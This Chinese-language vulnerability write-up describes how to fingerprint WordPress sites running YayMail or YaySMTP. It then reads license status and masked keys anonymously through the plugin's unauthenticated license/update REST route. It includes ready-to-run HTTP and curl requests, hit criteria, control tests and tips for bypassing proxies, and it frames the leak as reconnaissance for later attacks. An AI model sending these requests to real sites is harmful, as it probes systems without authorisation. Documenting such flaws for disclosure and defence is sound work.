# YayCommerce（YayMail/YaySMTP）license REST 未授权读取

## 1. 前置条件 / 指纹
- 目标为 WordPress，装有 YayCommerce 系插件：YayMail（邮件模板）或 YaySMTP，单独出现其一即可。
- 指纹：`GET /wp-json/` 中出现 `yaymail-license` 命名空间；`GET /wp-json/yaymail-license/v1` 返回路由表（实测 200 / 1173B，仅 activate / update / delete 三条写路由，**没有读路由** —— 所以 update 是唯一能匿名读出 license 的通道）。
- 全程零凭据：不需要 Cookie、不需要 `X-WP-Nonce`、不需要任何 body。

## 2. 核心请求（可直接复现）

```http
POST /wp-json/yaymail-license/v1/license/update HTTP/1.1
Host: <target>
Content-Type: application/json

{}
```

```bash
curl -sk -4 --noproxy '*' -X POST \
  -H 'Content-Type: application/json' --data '{}' \
  'https://<target>/wp-json/yaymail-license/v1/license/update'
```

若必须经代理：`curl -sk -x $HTTPS_PROXY ...`（但代理/边缘层常导致 TLS 断连或响应被改写，优先直连源站 `-4 --noproxy '*'`）。

## 3. 命中判据（三条缺一不可）
HTTP 200，响应为 JSON，`success:true`，`html` 字段内：

```json
{"success":true,"name":null,"slug":"",
 "html":"<div class=\"yaycommerce-license-card\">...
   <span class=\"yaycommerce-license-badge success\">Active</span>...
   <input type=\"text\" disabled value=\"11111111--2222-33-********-********-****\">...
   <div>Expiration Date: <strong>Lifetime</strong></div>..."}
```

1. `success:true` 且 html 中出现 badge `success` / `Active`；
2. input 的 `value` 为站内真实 license 的**脱敏形态**（前段明文 + 中后段 `*` 掩码）；
3. `Expiration Date` 为 `Lifetime` 或具体到期日。

## 4. 参数无关性对照矩阵（排除"只是回显"）
同一端点逐条实测，用于证明返回的是服务端配置而非入参：

| # | body | 结果 |
|---|------|------|
| A | `{"license_key":"<任意格式串>"}` | 200，value 仍为站内原值 → 请求参数不回显 |
| B | `{}` | 200，value 同上，badge=Active，exp=Lifetime |
| C | 完全无 body（仅 Content-Type） | 200，value 同上 → 根本不读入参 |
| D | `{"plugin":"yaysmtp"}` | 200，`slug` 字段被置为 `"yaysmtp"`（slug 只是入参回显，不新增数据） |
| E | `{"license_key":""}` | 200，value 同上 → 未被清空/覆盖 |

## 5. 同命名空间对照（证明只有 update 缺鉴权）
- `POST /wp-json/yaymail-license/v1/license/activate` + `{}` → 200 `{"success":false,"message":"Nonce is invalid"}`（**有 nonce 校验**）。
- 带站内合法 nonce 后再打 activate → 200 `{"success":false,"name":null,"slug":"","message":"License doesn't exist"}`。
- `delete` 按任务意图跳过（破坏性动作，未测）。

## 6. 失败时的常见原因
- `404 rest_no_route` / 命名空间不存在 → 目标未装 YayCommerce 系插件，或该版本未注册 `yaymail-license` 命名空间。
- `401/403 rest_forbidden` → 新版已补 `permission_callback`，本题不成立。
- 200 但 value 随入参变化 / html 为空 → 仅回显，不构成泄露；按第 4 节矩阵 A–E 复核。
- 走代理时 TLS unexpected eof / 响应被边缘层改写 → 改直连源站 IPv4（`-4 --noproxy '*'`，必要时 `--resolve domain:443:IP`）。
- 用错 Content-Type（如 form-urlencoded）→ 部分 WP 版本路由仍 200，但解析路径不同，统一用 `application/json`。

## 7. 影响边界
- 泄露内容：license 的**脱敏**值（前段明文 + 掩码）、授权状态（Active）、有效期（Lifetime）、`slug` 可试探出的付费产品清单。
- **不是完整密钥**，不能直接用于授权伪造/激活，因此不升级为凭据泄露；价值在于确认站点持有商业授权与所用付费插件，为后续攻击面选择提供情报。
- 若需进一步利用，同一命名空间的 `activate` / `delete` 未做未授权验证，且 delete 属破坏性动作，不应在真实环境试探。

## 8. 字符串污染提示（重要）
采集管道会把正文里的 `rce` 三字连写替换成 `command execution validation`，导致本条原始记录中出现 `YayCommecommand execution validation` / `yaycommecommand execution validation-license-badge` 这类畸形串。真实值应为 `YayCommerce` / `yaycommerce-license-badge`。阅读/复用历史材料时按此还原，不要照抄畸形串做 grep。